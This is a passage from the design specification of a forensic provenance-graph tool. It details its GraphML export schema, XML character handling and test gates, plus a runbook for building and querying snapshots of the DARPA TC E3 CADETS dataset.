**Two namespaces of name, and a rule for each.** A `<key>` has an `id`, which is
what `<data key=...>` refers to, and an `attr.name`, which is what a consumer's
tooling shows. Every id is the name prefixed `d_`, with **one exception**: the
edge's kind is `d_edge_kind` with `attr.name="kind"`. GraphML key ids are unique
across the document and `kind` is a property of both a node and an edge, so two
keys may not both be `d_kind`; the node's keeps the plain id.

**Element ids are document-scoped.** A node is `g{i}_n{id}` and an edge
`g{i}_e{id}`, where `i` is the graph's index and `id` the decimal `NodeId` or
`EdgeId`; an edge's `source` and `target` carry the same `g{i}_` prefix. The
prefix exists because ids must be unique across the whole document, and the
same node appears in two graphs when a selector matches two entities. The
prefix is part of the contract. **The identity a consumer joins on is `d_entity`**, not the element id: node and edge ids index
into this document and renumber on the next build, which is the argument
`render/json.rs` makes for its `identity` field.

#### 13.4.2 One key table for the whole format

Every document declares **every key**, in the order graph, node, edge, whichever
query produced it. A closure document therefore declares path-only keys
(`d_to_selector`, `d_after`, `d_from_matches`, `d_to_matches`, `d_on_route`) and
never uses them, and a path document likewise declares `d_at` and
`d_truncation_reason` and never uses them. That is deliberate: a published
format whose schema head is the same for every answer is easier to consume and
to validate against than one whose
declared key set shifts with the query kind. A declared key with no datum is
valid GraphML. The converse is not, and is what the renderer must never do: a
`<data>` whose key is not declared is well-formed XML and an invalid GraphML
document.

#### 13.4.3 Graph-level data

Everything a reader needs to avoid misreading the answer, and nothing
timing-dependent, so output stays byte-stable across runs — the rule
`subgraph_json` already states. A datum that does not apply is **absent**, never
an empty string or a sentinel.

| Key | Type | Present | Source |
|---|---|---|---|
| `export_schema_version` | int | always | the constant in 13.3 |
| `query_kind` | string | always | `QueryKind::name()`, or `path` |
| `selector` | string | always | as typed; for `path`, the **from** selector |
| `to_selector` | string | `path` only | the **to** selector |
| `host_filter` | string | only when `--host` was given | as typed |
| `target_node` | string | when there is a target | the target's element id, `g{i}_n{id}` |
| `target_entity` | string | when there is a target | 32-hex `EntityId`: the id that survives a rebuild |
| `at` | string | closure queries | RFC 3339 observation time |
| `after` | string | `path` only | RFC 3339 start bound |
| `from_matches`, `to_matches` | long | `path` only | how many nodes each selector matched |
| `complete` | boolean | always | the answer's completeness |
| `truncation_reason` | string | when a budget cut a closure | `reason_name`; never in a `path` document, which has no budgets |
| `source` | string | always | the snapshot's source name |
| `snapshot_format_version` | int | always | `aetia_graph::FORMAT_VERSION` |
| `snapshot_node_count`, `snapshot_edge_count` | long | always | whole-snapshot counts |
| `read_truncated` | boolean | always | the build stopped early |
| `limit_applied` | long | **only when a limit applied** | the `--limit` the build used |
| `deduped` | boolean | always | the build collapsed duplicate edges |
| `verified` | boolean | always | `--verify` checked every section before this answer; `false` means nothing was checked, never that a check failed |
| `unrepresentable_chars` | long | always, in every graph | 13.5 |

Notes on the table:

- **`d_selector` and `d_to_selector` are the JSON document's `from` and `to`.**
  A path document echoes the query it answers, as the JSON `path` result does
  with `from`, `to`, `after`, `from_matches` and `to_matches`; the GraphML names
  `selector` and `to_selector` because `selector` is the one key every query
  kind shares.
- **`target_node` is a node reference**, the id of the `<node>` element in the
  same graph (`g{i}_n{id}`), built from the same graph index and node id as that
  element, so within a document every reference to a node is an element id, as an
  edge's `source` and `target` are. `target_entity` is the identity that
  survives a rebuild, and is not decoration for the same reason 13.4.1 gives.
- **`limit_applied` is `attr.type="long"`**, emits the number when a limit
  applied, emits **no element** when none did, and has **no `<default>`**.
  Absence means uncapped. A `0` default would turn "uncapped" into "capped at
  zero", which is the opposite statement.
- **`unrepresentable_chars` is written by the wrapper**, into every graph,
  carrying the document-wide total, like every other document-level fact in this
  table. A character replaced in the last node of the last graph must still be
  counted and a fragment already written cannot be amended, so each fragment
  leaves a placeholder and the wrapper fills all of them with the one total. A
  consumer reading one `<graph>` as one answer therefore gets the count from
  that graph alone.
- **`unrepresentable_keys` is written by the element it describes**, not by
  the wrapper, and only when that element’s own data was altered: an element
  without it was not altered. It carries `key=count` pairs, space-separated and
  sorted, so the datum is bounded by the number of keys the scope declares
  rather than by the graph’s size. The key names are this renderer’s own, never
  telemetry, so they are written unescaped and are not themselves counted.
  **All three scopes declare it**, because the graph carries data of its own and
  `selector` is text the operator typed. A GraphML id must be unique across a
  document even where `attr.name` is shared, so the three ids are
  `d_graph_unrepresentable_keys`, `d_unrepresentable_keys` and
  `d_edge_unrepresentable_keys`, all with the name `unrepresentable_keys`, as
  `edge_kind` already carries the name `kind`.
- **Integer widths.** GraphML's `int` is 32-bit signed and `long` is 64-bit. A
  key whose value comes from a `u64`, a `usize` or a `u32` that can exceed
  `i32::MAX` is `long`; a key bounded well inside 32 bits is `int`. So
  `export_schema_version`, `snapshot_format_version` and the two ports are
  `int`, and the counts and `limit_applied` are `long`.

#### 13.4.4 Node data

One key per attribute `NodeView` exposes, declared in this order: `kind`,
`entity`, `first_ts`, `last_ts`, `pid`, `ppid`, `uid`, `gid`, `local_port`,
`remote_port`, `path`, `cmdline`, `exe_path`, `username`, `local_addr`,
`remote_addr`, `host`, `names`, `programs`; then the role keys of 13.4.5, then `unrepresentable_keys`
(`d_unrepresentable_keys`). Types: `kind`, `entity`, `first_ts`,
`last_ts`, `path`, `cmdline`, `exe_path`, `username`, `local_addr`,
`remote_addr`, `host`, `names` and `programs` are `string`; `pid`, `ppid`, `uid` and `gid` are `long`, because a
`u32` id above `i32::MAX` is storable and real (only `u32::MAX` is the absent
sentinel); `local_port` and `remote_port` are `int`; the four role keys and
`on_route` are `boolean`; `severance_reason` and `severed_direction` are `string`.

Timestamps are RFC 3339 strings, matching the JSON document rather than the raw
`i64`, and a kind is rendered by `name()` rather than `{:?}`. That split is
deliberate: `dot.rs` formats kinds with `{:?}` because a picture may show a Rust
identifier, and `json.rs` uses `name()` because an interface may not change its
vocabulary when someone renames an enum variant. An absent `Option` emits **no
`<data>` element**, which is how GraphML says absent. It does not emit an empty
string, because an empty `cmdline` and no `cmdline` are different facts.

**`names` and `programs` are the two lists of the query JSON, as JSON text:**
`[{"path":"/tmp/a","ts":"…"}]`. GraphML has no list type, and a separator would not
do, since a file name can hold any character but `/` and NUL. The time asked about bounds
both as it does there, and an empty list gives no `<data>` element. JSON has an escape
for the characters of 13.5, so none is ever replaced in a list, while the same character
in `path` is. A node a `path` search found severed has its lists too, which the query
JSON, giving only its id, direction and reason, does not show.

**`gid` was here before the query JSON had it.** That document omitted it until
its `schema_version` 5, because adding it alone would have moved the version,
and this one was new and had none to move. Both carry it now, so the two
interfaces agree about a `Group` node.

#### 13.4.5 Roles

Four role keys, all boolean and emitted on every node, none exclusive of
another: `is_target`, `is_root`, `is_truncated_frontier`, `is_severed_frontier`.
**A node may carry several roles at once.** `dot.rs` already handles a target
that is also a budget frontier, because "an answer can be truncated, severed, or
both"; four independent booleans cannot lose that the way a single `role` string
would.

On a severed frontier, and only there, two further data can be emitted:
`severance_reason` (string, the node's drop reason), which is absent when the
node recorded none, and `severed_direction` (string), which is always emitted.
`severed_direction` comes from the **same** `severance_direction` function the
query JSON uses, so the two documents cannot disagree about what a node lost. It
has four values: `inbound`, `outbound` and `both`, and `none`, which is
unreachable by construction (a node enters a severed list only when severed in
the direction of travel) and is kept so the function can never panic.

**A path document adds `on_route` (boolean) to every node**, and a closure
document never emits it. It is `true` for each hop of the route and `false` for a
node the search expanded and found severed that the route never visits. It
exists so a consumer need not infer route membership from document order, which
is a rendering detail: hops come first, then off-route severed nodes in
ascending id order, and the order of the hops is carried by the edges. In a
path document `is_target` marks the route's last node, and `is_root` and
`is_truncated_frontier` are false throughout, because a path search has neither
concept.

A path document is a **deliberate extension of the JSON shape, not a copy of
it.** JSON's `severed` array lists a severed node as id, direction and reason,
and its `nodes` hold only the route. Here an off-route severed node is a full
node, carrying its own attributes as well, with the same flags,
through the same emitter as every other node, because an unproven absence that
did not say where the search hit the gap would be a number with no place. A
path with no route is a `<graph>` with no hops, still carrying `d_complete`, the
query echo and any severed nodes, and no `d_target_node`.

**Four facts of the JSON path document have no key here, because the edges the
document carries in full determine them.** The route's edges run in route order,
source to target (the search follows edges forward only). The start is the
on-route node (`d_on_route` true) that is the `source` of a route edge and the
`target` of none; it carries `is_target=false` and `is_root=false`, so no flag
marks it. The end is the node with `d_is_target` true. `result.route.from` and
`result.route.to` are therefore those two nodes' `d_entity` or element ids,
`result.hops` is the number of edges in the graph that join on-route nodes, and
`result.start_ts` and `result.end_ts` are the `d_ts` of the edge leaving the
start and of the edge entering the end. The degenerate case is a route with
`from == to`: one node, which is also the target, zero edges, `hops` 0, and
`start_ts == end_ts ==` the graph's `d_after`, since the search had no edge to
take a time from. A document with no route has no on-route node and none of
these facts.

#### 13.4.6 Edge data, and no display collapse

Edge keys: `edge_kind` (`attr.name="kind"`), `ts` (RFC 3339), `source_offsets`
(space-separated decimals), `source_offset_count` (long) and
`edge_unrepresentable_keys` (`attr.name="unrepresentable_keys"`, `key=count`
pairs, emitted only when this edge’s own data was altered).

Offsets are emitted in the order `source_offsets()` returns them, which is the
order the snapshot stores; the renderer sorts nothing. A test pins that every
stored edge is one element carrying its offsets, in that order.

Four tests compare them to the query JSON's, each running one query through the
dispatch twice, once as JSON and once as GraphML, and comparing the offsets
**per edge**, keyed by the graph index and the edge id parsed out of
`g{index}_e{id}`, each edge's list sorted. Per edge, not document-wide: the same
offsets attached to the wrong edges leave both documents well-formed, each
passing its own gate, and a multiset of every offset in the document would not
notice. Each also checks every edge's `source_offset_count` against the list it
counts, and refuses to pass on an empty comparison, since two empty maps are
equal. Both documents are driven through the query entry points, so what is
compared is what the CLI emits, not what the renderers return in isolation.

The four cover a single-match `why`, a selector matching two entities (so the
document holds `g0` and `g1`), a `path` answer, and an edge carrying several
offsets after duplicate-edge collapse. The last two cases exist because the
first two cannot reach them: with one graph an edge id is unique on its own, so
keying by graph index proves nothing, and every shared fixture gives each edge
exactly one offset, so nothing else distinguishes "the offsets agree" from "the
single offset agrees". Both were confirmed by mutation — pinning every edge id
to `g0` fails only the multi-graph case, and emitting only an edge's first
offset fails only the collapse case. The `path` case was **not** shown to catch
a mutation nothing else catches, and is kept as a guard on the second document
shape rather than as new coverage.

`source_offsets()` returns an empty slice when a
rotted offset index makes it fail closed. The edge then carries
`source_offset_count` 0 and **no** `source_offsets` datum, never an invented ordinal — the refusal
`EdgeView::source_offset` documents: a record ordinal is the evidence this crate
exists to carry, and inventing one would point an operator at a record that did
not produce this edge. That is what the renderer does with
such an edge; the commands no longer print the result, because `check_reads`
refuses it.

`render::collapse` folds every edge sharing `(src, dst, kind)` into one row for
text and DOT. **GraphML emits one element per stored edge.** A default build
already stores one edge per `(src, dst, kind, ts)` carrying many offsets, so the
display collapse would hide a distinction the snapshot kept, and `CollapsedEdge`
documents that the collapse is display-only and must never propagate.
`source_offset_count` carries the multiplicity a reader needs.

#### 13.4.7 The `<desc>`

The document's `<desc>` states, in the document itself, that the edge set is the
traversal tree plus every time-valid edge the walk crossed between two included
nodes, and **not** the full induced subgraph on those nodes. A consumer who
loads the file into a viewer, counts edges and concludes the graph is sparser
than it is has been misled by an omission, so the omission is stated in the
artifact and not only in these docs. The same text says that node ids are local
to the document, points at `d_entity` as the identity that survives a rebuild,
and describes `d_unrepresentable_chars`.

#### 13.4.8 What the export leaves out of the JSON document

**The JSON document's `provenance.inputs` manifest is omitted, on purpose.** The
manifest says how the snapshot was built (each input file and the records read
from it); it does not say what the answer says, and this document is a query
answer. The build-level facts that qualify an answer — `read_truncated`,
`limit_applied`, `deduped` and the snapshot's counts — are carried as graph-level
data. A consumer that needs the manifest has `inspect --format json`, or the
query's JSON document.

### 13.5 Characters XML cannot hold

A path, cmdline or username reaching this renderer is valid UTF-8, guaranteed by
`&str`. **XML 1.0 forbids most C0 control characters anyway** — everything below
U+0020 except tab, newline and carriage return, plus U+FFFE and U+FFFF — and no
escaping makes them legal: `&#x1;` is as invalid as the raw byte. Real telemetry
contains them; a filename with a `0x01` in it is a thing an adversary can create
for exactly this reason. Three candidates, and the ruling:

1. **Refuse the export.** One hostile filename then blocks an answer covering
   seven thousand nodes. Rejected.
2. **Drop the attribute.** A value read and discarded in silence is the single
   thing this project treats as a defect. Rejected.
3. **Replace and count.** Each illegal scalar becomes U+FFFD, and the graph-level
   `unrepresentable_chars` datum carries how many were replaced across the whole
   document. **Chosen.**

This is the counter discipline applied to an output instead of an ingest: the
value is altered, the document says so, and the count is a fact in one unit that
nothing totals against anything else. **The count is of replacements
performed**, so one character appearing in two graphs counts twice; it is not a
count of distinct characters or of distinct values. The one total is repeated in
every graph (13.4.3). U+FFFD itself is legal XML and passes through
unchanged, uncounted, as does every scalar from U+10000 up. A consumer that
needs the exact bytes has the JSON document, which can hold them.

**The count alone did not say where.** A reader could not recover that from the
document either: because U+FFFD passes through unchanged, a substituted
character and one the value already carried are the same bytes, so scanning for
it finds candidates and proves nothing. Measured on the renderer as it stood,
the document for a node whose path held a `0x01` carried
`<data key="d_unrepresentable_chars">1</data>` and
`<data key="d_path">/tmp/a\u{fffd}b</data>`, and nothing saying the path was
the value that had been altered.

So the altered element now names what was altered: `unrepresentable_keys`, on
the graph, node or edge whose own data the replacement happened in, as
`key=count` pairs (13.4.3). The document-wide count is unchanged and still means
replacements performed — this adds a location, it does not re-count.

**The counts reconcile, and that identity is what makes them trustworthy.**
Every replacement happens inside exactly one element’s datum, so summing the
per-element counts over a whole document gives `unrepresentable_chars` exactly.
A test asserts it, and asserting it is what found the graph scope missing: with
the records on nodes and edges alone, a `why` whose selector and whose node path
each held a `0x01` published `<data key="d_unrepresentable_chars">2</data>`
with one node naming `path` and nothing naming the other. The records accounted
for 1 of 2 — a document that counted a replacement no element owned. The
reachable case is not contrived: `selector` is the operator’s own text, and
querying a file whose name holds a control character is the case this section
exists for.

What a consumer still cannot get from this document is the original characters,
which is inherent: XML 1.0 cannot hold them, which is why they were replaced.

`unrepresentable_chars` is `0` in the three golden documents, which pin it, so
the figure is stated rather than inferred from a missing key — the
same reasoning as `attributes: every present value was usable (0 dropped)`. No
element in them carries `unrepresentable_keys`, which is the consistent
statement: the key is emitted only by an element that was altered, and in those
three documents none was. Their sum is therefore 0, which reconciles against
the stated 0.

### 13.6 Escaping

Five characters are escaped in text and attribute values: `&` to `&amp;`, `<` to
`&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&apos;`. Escaping is a **single
pass over the input's characters, and the output is never rescanned**, so an
entity is never escaped twice; that guarantee comes from the structure of the
loop and not from the order of its arms. The double-escaping of `&` is the
classic defect in hand-written XML and has its own test. The same pass performs
the replacement of 13.5.

A sixth character is written as a numeric reference: **a carriage return is
emitted as `&#13;`**. XML 1.0 section 2.11 obliges a parser to turn a literal CR,
and CRLF, into a single LF before the application sees the data, so a literal CR
in a `cmdline`, `path` or `username` would be read back as LF: the value changed
and 13.5's count silent. Line-ending normalisation acts on literal characters,
and a reference is still ordinary text at that point and resolves to CR
afterwards, so the value is preserved exactly and nothing is counted. Tab and
newline stay literal: every value this renderer emits is element content, never
an attribute value, and neither is altered when read back from element content.

### 13.7 Size

The document is built in a `String`, as the JSON document is. A closure of
`why path:/tmp/vUgefal` on the E3 trace is 7,296 nodes (§3.1's evaluated result
of 7,301 is, by §10's cross-check between two separately executed runs and not
a measurement of its composition, that closure plus the five nodes its forward
anchor adds), and the same closure against a `--no-dedupe` build holds
**280,584 edges** (`e3-run.md`), which is the realistic upper bound. That is recorded in
`limitations.md` rather than engineered away: no streaming writer, because
nothing has needed one, and adding one now would be the only part of this design
with no measurement behind it.

### 13.8 Tests, and what the gate does not check

**Well-formedness is the failure mode golden files cannot catch**, since a
malformed document that matches a malformed golden file passes forever.
`tests/golden.rs` therefore parses every GraphML document it checks with
`quick-xml`, a **dev-dependency only**: it is absent from the dependency graph of
a normal build, which is the argument that distinguishes it from `evtx`. The
parser has every check enabled and, beyond well-formedness, asserts what a
well-formed document can still get wrong: one `<graphml>` root, every `<key>`
before the first `<graph>`, unique key ids, unique node and edge ids, every
`<data>` key declared and declared `for` the element that encloses it, every
datum's text matching the `attr.type` its key declares, and every edge endpoint
resolving to a node **of the graph that holds the edge**. A test drives the gate
against deliberately bad documents to show it rejects them and says why.

Golden files in `crates/aetia-cli/tests/golden/` pin a `why` on a
file a process dropped, a closure with a severed frontier, and a path; the ten
existing text, JSON and DOT goldens are unchanged, which is what proves that no
existing output moved. Further tests pin byte-stability across two runs, a negative path
as a valid document, one `<graphml>` root for a multi-match selector, and the
replacement count across graphs at the dispatch site.

**Two limits the gate used to carry, and the one that remains.**

A datum's text is now checked against the `attr.type` its key declares.
`boolean` accepts `true`, `false`, `0` and `1` and nothing else, `int` must fit
32 bits and `long` 64 so the width rule of 13.4.3 is enforced at the narrow end,
and a key declaring a type GraphML does not define is rejected on the
declaration. A key that declares no type promises nothing and is not checked.

Endpoint resolution keeps one frame per open `<graph>`, so a `<graph>` nested
inside a `<node>` — which GraphML permits and this renderer never emits —
resolves its own edges and never stands in for the graph around it. The old
single current graph was worse than imprecise: a nested graph emptied the one
node and edge set, which took the enclosing graph's pending edges with it, so a
document with a dangling endpoint was **accepted**; and where the check did run
across a nesting it named a legitimate node as the defect. Both were measured
against the parser as it stood rather than argued from reading it.

**What remains:** the gate reads the document against the document's own
declarations, never the declarations against the model behind them. A `pid`
declared `string`, or a `long` key whose Rust type is `u32`, would both pass, so
the choice of declared type is still held by the renderer and pinned by the
golden files. It is a check on this renderer's output and not a conformance
validator for arbitrary GraphML: `<default>`, `<port>`, `<hyperedge>` and
`edgedefault` go unexamined, and `attr.name` is not required.

### 13.9 What this does not do

- No whole-snapshot export, and no Neo4j, Kuzu or Arrow writer.
- No GraphML **reader**. Writing XML needs no parser; reading one does, and
  nothing in the project wants to import a graph.
- No change to any existing output. The text, JSON and DOT renderers emit exactly
  what they emitted before, which the unchanged golden files prove rather than
  assert.
- No new query semantics. This renders an answer the five queries already
  produce, and if it ever needs a traversal to behave differently, that is a
  different design pass.

---

## Appendix A. Running Aetia against DARPA TC E3 CADETS

This appendix is the operational runbook for the gate in section 10. It is kept
in this document rather than a file of its own so the project ships one
specification, not a shelf of documents.

This is a manual gate, executed once when the data is available. It is
deliberately not part of CI: the input is large — the release's `README-E3.md`
states no size, and the CADETS topic measures 3.17 GB across its three files —
and lives behind a third-party download.

Build the binary once with `cargo build --release -p aetia-cli`. Commands below
are written as `aetia`; run `./target/release/aetia` or put it on your `PATH`.

### 1. Get the data

The E3 release is indexed by `README-E3.md` in
`github.com/darpa-i2o/Transparent-Computing`, which links a Google Drive folder
hosted by Five Directions Inc. From it you need:

- `data/cadets/` — the CADETS traces. The README lists
  `ta1-cadets-e3-official`, `ta1-cadets-e3-official-1` and
  `ta1-cadets-e3-official-2` among the topics containing good data, and says
  only that some topics do not. It calls these *topics*, not files, and gives
  no filenames, extensions or sizes for what is in the Drive folder — so match
  what you find there against that list rather than expecting those names
  verbatim.

  The `ta1-cadets-e3-official` topic is **three files**,
  `ta1-cadets-e3-official.bin`, `ta1-cadets-e3-official.bin.1` and
  `ta1-cadets-e3-official.bin.2`, 3.17 GB together. Each is a complete,
  self-contained Avro object container with its own header and schema, so they
  **cannot be concatenated** into one file: pass all three to `aetia build`, in
  stream order. They are chunks of one stream cut at a fixed record count, not
  three captures: the first holds exactly five million records, and it defines
  everything it references because it is the start of the stream. The
  commands below call them `<part1>`, `<part2>` and `<part3>`.

  Take all three. `/tmp/vUgefal`, the path §4 asks about, occurs only in the
  third, so a build of the first part cannot answer the question this project
  exists to answer, and the second and third built alone would be full of
  `whose subject was never defined` drops that are an artefact of where the
  stream was cut and not damage in the data.

  If what you download is compressed or archived, decompress it first: `aetia
  build` reads Avro files, not archives. The README does not say what
  format the Drive files arrive in.
- `schema/TCCDMDatum.avsc` — only needed if a file turns out not to be an Avro
  object container. `aetia build` will tell you if so.

There is deliberately no fetch script. The release lives in a Google Drive
folder and Drive does not serve those files to an unattended downloader;
anything claiming to automate this would be a script that silently fetches
nothing. Download by hand: open the Drive folder linked from that README, take
what corresponds to the three topic names above from `data/cadets/`, and take
`schema/TCCDMDatum.avsc` only if a build reports that an input is not an Avro
object container.

Do not commit any of it. `.gitignore` excludes `*.aetia` snapshots and the E3
schema and tarball paths, but **not** trace files — a trace placed inside the
repository is not ignored and could be committed. Keep the data outside the
repository: it is third-party, it is large, and this section makes the dataset
a documented gate rather than a checked-in fixture.

### 2. Build a snapshot

    aetia build path/to/<part1> path/to/<part2> path/to/<part3> -o cadets-e3.aetia

If the build fails with "file is not an Avro object container; pass --schema",
pass the schema, which applies to every input:

    aetia build path/to/<part1> path/to/<part2> path/to/<part3> \
        -o cadets-e3.aetia --schema path/to/TCCDMDatum.avsc

**Which edge count this produces.** The commands above collapse duplicate edges,
because that is now `aetia build`'s default (§5, §7), so they reproduce the
**right-hand** column of §5's table: 1,761,817 edges, and a summary carrying the
`EDGES DEDUPLICATED` line. Add `--no-dedupe` to reproduce the left-hand column
— 6,336,441 edges — which is the figure §10 and `docs/e3-run.md` publish for
the executed ingest half of that gate, because it ran before the default existed.
Everything else in the summary is the same either way: both forms read the same
records, drop the same records for the same reasons, and report the same
`duplicate edges`, which is counted before any collapse. Record which form was
run alongside the numbers, as §5 of this appendix requires of a commit hash and
for the same reason — and `aetia inspect` reports it from the snapshot, so a
file whose provenance was not written down can still be asked.

**Order matters.** The inputs are one stream and `source_offset` numbers its
records continuously across them, so a wrong order yields a valid-looking graph
whose offsets point at the wrong records. Name the parts explicitly, as above;
do not rely on a shell glob, which sorts `…bin.10` before `…bin.2`. `build`
prints `INPUTS OUT OF ORDER` and names both files when an input begins before
the previous one ends. That is the lenient build, which still writes a snapshot.
Under `--strict` the build instead fails, when that is the first condition
tripped, with
`strict: out_of_order = 1 while indexing the input` and writes no snapshot; the
error names no files, so a `--strict` failure needs the inputs re-run without
the flag to see which pair overlapped.

That check is conservative by design and is a guard against the common
mistake, not a proof that the inputs are in order. For each input it records the
first and last event timestamp, in file order (events with a timestamp of zero
or less are no part of the span), and compares an input's first with the last
of the previous input that had a span; an input with no events is skipped. It
deliberately does not use each file's minimum and maximum, and that choice can
only produce false negatives for a mis-ordered pair, never a refusal of a
well-ordered one. A flag means the later input starts before the earlier one
finished, and on an ordered trace that cannot happen, so the check never refuses
a genuinely well-ordered build under `--strict`. A flag is not a proof that the
two files' full extents intersect: with a file that is internally unordered,
`[100, 50]` followed by `[40]` flags a pair whose extents are disjoint, and that
input is mis-ordered all the same. Conversely it can miss a mis-ordering when
the records inside a file are not themselves ordered by timestamp, so a clean
result means only that this check found nothing.

Pass one indexes entities across all three inputs before pass two maps any
event, so an event in the third that names a subject defined in the first
resolves. Each input is read twice, once per pass: allow for twice the I/O of
the inputs' combined size.

**Check the read first.** The last line of the summary is one of three forms,
and it is the line to read before trusting any other number on the page:

- `read: complete` — every input was read in full and nothing stopped it early.
- `READ TRUNCATED: a decode error stopped the Avro stream; …` — the Avro stream
  hit a decode error, nothing after it, in that input or any later one, was
  read, and the graph is partial. The inputs are one stream, and records after a
  break are not a trustworthy continuation. This form is a sentence, not a
  `read:` line.
- `read: no decode error (bounded by --limit, see above)` — printed in place of
  `read: complete` when `--limit` was actually reached, directly under the
  `CUT SHORT BY LIMIT` line it refers to. A bound the operator asked for is not
  damage, and printing `complete` under that line would read as "the whole trace
  was read". A `--limit` the trace never reaches is not a bounded run: the
  summary says `limit: N source records (not reached)` and the last line is
  still `read: complete`.

A truncated read also produces `whose object was never defined`
events downstream: pass one never reached the records that define those
objects, so they are artefacts of the truncation, not real dangling references.

Record these from the summary. Pass one is the line starting `pass one:`:

- `records`, `entities`, `unsupported`, `malformed`, `duplicates`,
  `kind conflicts`, and whether the read was truncated (the last line). With
  several inputs `records` is the total across all of them, and it is the
  figure the manifest's per-input counts add up to.

Note whether an `INPUTS OUT OF ORDER` line is present. It appears only on a
lenient build, since `--strict` fails before any summary is printed, and it means
every `source_offset` in the snapshot is suspect.

Also record the `severed nodes` and `unattributable drops` lines. They do not
sum to anything and are not two halves of the drop total: `severed nodes`
counts NODES, `unattributable drops` counts ATTRIBUTIONS, one drop can mark two
nodes and many drops can mark one node, and a node marked in both directions is
counted once in the total and once in each direction. Read each on its own —
`severed nodes` says how much of the graph has a known gap at its edge, and
`unattributable drops` says how many attributions named an entity no mapped
edge ever named, so the gap could not be placed on a node at all. Reconciling
either against `dropped` will not balance, and nothing is missing when it does
not.

Pass two is the line starting `events seen:`:

- `events seen`, `mapped`, `dropped`, `malformed`, `unsupported`.

Those two lines are **two passes over the same input, not independent totals**.
A record whose envelope is damaged is counted malformed by both, so a single
damaged record shows up as `malformed: 1` on the `pass one:` line *and*
`malformed: 1` on the `events seen:` line — that is one record, not two. And
`events seen` counts CDM `Event` records plus the records pass two could not
identify, not every record in the trace: a ten-record trace holding three events
and one damaged record reports `events seen: 4`. Transcribe
both lines as they are printed, and read them with that in mind; the summary
itself says so in its `note:` line.

Then the `attribute conflicts`, `kind collisions` and `duplicate edges` line,
`nodes` and `edges` from the second line, the `node kinds:` and `edge kinds:`
breakdowns under it, and every
`unsupported entity records: N x <reason>` and
`unsupported events: N x <reason>` line. Those numbers are the ingest result.
The reason lines say what the unsupported counts are made of; see "Known
limits" for which are expected.

`--strict` fails the build, and writes no snapshot, on exactly eight
conditions: a malformed record, a line of an auditd log that is not a record, a kind conflict, a truncated read, inputs given
out of order, an event the graph rejects, a record read under a fallback
assumption, and several `.evtx` inputs to `--source sysmon`. The assumption is
the only one every adapter shares, because it is
checked on the shared `assumed_records` counter rather than in any adapter's
own arm: auditd reaches it with a `SYSCALL` that has no `arch=`, Sysmon with a
`SystemTime` standing in for a missing `UtcTime`. The last is the only one that
is a property of the INVOCATION rather than of anything in the input, and the
only one checked before a byte is read: a Sysmon `source_offset` is the
record's own `EventRecordID`, which restarts at 1 in every file, so across two
inputs an offset names no single record. CADETS adds a per-input base and its
offsets run on, so the condition is Sysmon's alone. It never fails on
`unsupported` or `duplicates`. Unsupported
records are ubiquitous in a real CADETS trace, so `--strict` is usable on real
data.

`--limit N` reads only the first N source records of the **whole trace**, not of
each input, in both passes, for a quick sample; the summary says
`CUT SHORT BY LIMIT`. When N falls inside the first input the later inputs are
recorded in the manifest with zero records. The entity set is
bounded too, so events whose subject or object is defined after record N are
counted as `never defined`. That is expected under `--limit`, not a damaged
input. `--strict` judges only the records read.

### 3. Inspect what was built

    aetia inspect cadets-e3.aetia
    aetia inspect cadets-e3.aetia --verify

`--verify` checksums every section and is slow by design; the plain form is
O(1) and is what you would use routinely. `--format json` is also accepted.

`inspect` reports the input manifest, so a snapshot names its own inputs: after
the `read:` line it prints `inputs: N` and one line per input, in the order they
were given, each with the file name (not the path) and the number of records
read from it. `inspect` lists the names in the order given and does not itself
check that order:

    inputs: 3
      1: ta1-cadets-e3-official.bin (5000000 records)
      2: ta1-cadets-e3-official.bin.1 (…)
      3: ta1-cadets-e3-official.bin.2 (…)

`--format json` carries the same list as `inputs`. The counts are what a record
ordinal is resolved against: a `source_offset` of 5,000,000 is the first record
of the second input. A read that stopped early shows here too: an input the
read never reached is listed with 0 records.

`inspect` also reports `severed nodes` (how many nodes lost an edge at ingest
or have a side the log never gives, and in which direction) and `unattributable
drops`, so a snapshot can describe its own drops long after the build summary has
scrolled away.

The same now holds for the read itself. On a line after `limit applied` and
before `verified:`, `inspect` prints either

    read: complete

or

    read: TRUNCATED (this graph is PARTIAL)

and `--format json` carries the same fact as `read.truncated`. That is the §2
check surviving into the artifact: the one line §2 ranks above every other
number is a property of the snapshot, so a graph built from a truncated read
says so for as long as the file exists, and a figure taken from it can be
traced back to a partial graph after the console output is gone.

`inspect` has two forms here where the build summary has three. A bounded run
is already stated by its own `limit applied: N source records` line, so the
read line on a bounded snapshot is `read: complete` — the read of what was
asked for hit no decode error.

**The fidelity counters reach the text surface too**, on the line directly after
`read:`, on every snapshot. Where all three are zero it reads

    fidelity: nothing dropped, assumed or weakly keyed (this build declared each of these; it did not decline to say)

and otherwise it names each count with its own unit:

    fidelity: 7 values dropped, 3 records assumed, 1 entity weakly keyed (three separate facts in three units, not a score)

The zero form is printed rather than omitted, for the reason the build summary's
attribute line is: silence leaves "nothing was qualified" and "nobody asked"
indistinguishable, and a measured zero is the useful answer. The parenthesis is
the warning §5 states in `format.rs` and `limitations.md`, carried to the place
a reader meets the three numbers: they are three facts in three units, and no
output totals them. Counts are not pluralised here either, so one dropped value
reads `1 values dropped`; the entity noun alone agrees with its number, because
it is the subject of `weakly keyed` rather than a unit appended to a count.
`--format json` carries the same three under `fidelity`.

### 4. Ask the question the project exists to answer

The TA5.1 ground-truth report for E3, under `ground truth/` in the same
release, is what names the CADETS attack artifacts. `/tmp/vUgefal` is the path
this project uses as its worked example, and it is confirmed against that
report: it appears there in the 2018-04-06 1100 CADETS "Nginx Backdoor w/
Drakon In-Memory" scenario. `README-E3.md` itself does not mention it.

    aetia why cadets-e3.aetia /tmp/vUgefal
    aetia why cadets-e3.aetia /tmp/vUgefal --format json > why.json

A bare argument is read as a file path; `path:/tmp/vUgefal` is equivalent. Exit
status 2 means no entity matched that path. If the selector matches several
entities, `why` can be narrowed with `--node <id>`.

Expect the path to resolve to more than one entity — a path that is created,
deleted and recreated is several objects in CDM, and Aetia explains all of
them rather than collapsing them.

A node marked `[severed frontier]` is where an explanation stops because
something that would have continued it is missing. The reason beside it is the drop
reason, so "Reading the drop breakdown" says whether it is an expected gap or
damage. The exceptions are `a unix socket whose other side the log does not name` and,
from Sysmon, `a process whose GUID the log does not give`, where nothing was dropped and
there is nothing to investigate. `--fail-on-truncated` exits 3 for this as well as for a
budget cap.

### 5. Record the result

Write the numbers from steps 2 and 4 into `docs/e3-run.md` alongside the exact
commit hash that produced them, and **every input**: the three file names in the
